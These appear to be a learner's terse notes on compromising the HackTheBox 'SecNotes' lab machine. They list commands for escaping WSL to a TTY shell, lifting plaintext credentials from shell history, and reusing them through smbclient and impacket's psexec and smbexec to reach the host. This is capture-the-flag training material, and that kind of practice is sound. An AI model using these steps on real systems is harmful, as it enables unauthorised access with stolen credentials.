Using SecNotes machine on HackTheBox

Spawning a TTY Shell - [https://netsec.ws/?p=337](https://netsec.ws/?p=337)

Impacket Toolkit - [https://github.com/SecureAuthCorp/impacket](https://github.com/SecureAuthCorp/impacket)

- where /R c:\windows bash.exe
- /R is for recursive
- where /R c:\windows wsl.exe
- wsllocation whoami
- bashlocation
- uname -a
- we are on a non-tty so we need to elevate or escape from here
- python -c "import pty;pty.spawn('/bin/bash')"
- search for tty excape cheatsheet on google
- now we got tty shell
- pwd
- ls -la
- history
- there we can see an smbclient command with user and password
- ![[Pasted image 20250503203459.png]]
- copy username:password
- new tab
- smbclient -U username"password \\\\\\\\ip\\\\c$
- ls
- here we go the fileshare access but its not a root terminal this can be used just to retrieve flags in ctf but not priv escalation.
- so exit
- on google search impacket github
- cd /opt
- git clone impacket
- cd impacket/
- pip3 install .
- psexec.py username:password@ip
- failed
- smbexec username:password@ip
- we got semi-interactive shell
- its kind of full access but to get full interactive shell you can search on google
